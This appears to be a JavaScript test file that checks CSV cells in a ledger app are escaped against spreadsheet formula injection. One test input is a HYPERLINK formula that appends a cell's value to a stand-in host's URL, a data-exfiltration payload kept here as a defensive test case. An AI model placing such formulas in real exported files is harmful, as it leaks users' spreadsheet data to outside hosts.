/**
 * LEDGER-FILE-1: how a cell of a file is written. Everything is invented.
 */
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';

import { csvCell, csvSheet } from '../../apps/web/src/list-declaration.js';
import {
  givenBackCell,
  givenBackLine,
} from '../../packages/runtime/src/report-csv-cell.js';

test('a cell never starts a formula, and a negative amount stays a number', () => {
  for (const text of ['=A1', '+1x', '-x', '@x', '\tx', '-', '-1.', '-1+2'])
    assert.equal(
      csvCell(text),
      `'${text}`,
      `${JSON.stringify(text)} could become a formula`,
    );
  // `csvCell` alone takes every cell for text; `csvSheet` knows a figure.
  assert.equal(csvCell('-5.00'), "'-5.00");
  assert.equal(
    csvSheet([
      ['-5.00', '0.00', '12', '=1+1', '-1+2', '2026-01-31', 'a, "b"'],
      ['+7.00', '-5.00\n', '1,234.50'],
    ]),
    `-5.00,0.00,12,'=1+1,'-1+2,2026-01-31,"a, ""b"""\r\n'+7.00,"'-5.00\n","1,234.50"\r\n`,
  );
});

test('EXCEL-IN-1: a row that is given back runs nothing, and is read again as it was', () => {
  for (const text of [
    '=HYPERLINK("http://example.test/?"&A2,"open")',
    '+1 555 0100',
    '@home',
    '-1+2',
    ' =A1',
    '\t=A1',
    "'=A1",
    "''+1",
  ]) {
    const line = givenBackLine([text]);
    assert.ok(line.startsWith(`"'`), `${JSON.stringify(text)} could run`);
    const cell = line.slice(1, -1).replaceAll('""', '"');
    assert.equal(givenBackCell(cell), text);
  }
  for (const text of ['-5.25', '-1,234.50', '7', '', "o'clock", "'quoted'"]) {
    assert.equal(givenBackLine([text]), `"${text}"`);
    assert.equal(givenBackCell(text), text);
  }
});

test('the whole ledger is offered nowhere until the shared act carries it', () => {
  for (const root of ['pilot-composition-root.ts', 'composition-root.ts'])
    assert.doesNotMatch(
      readFileSync(`apps/api/src/${root}`, 'utf8'),
      /ledgerFiles/u,
    );
});
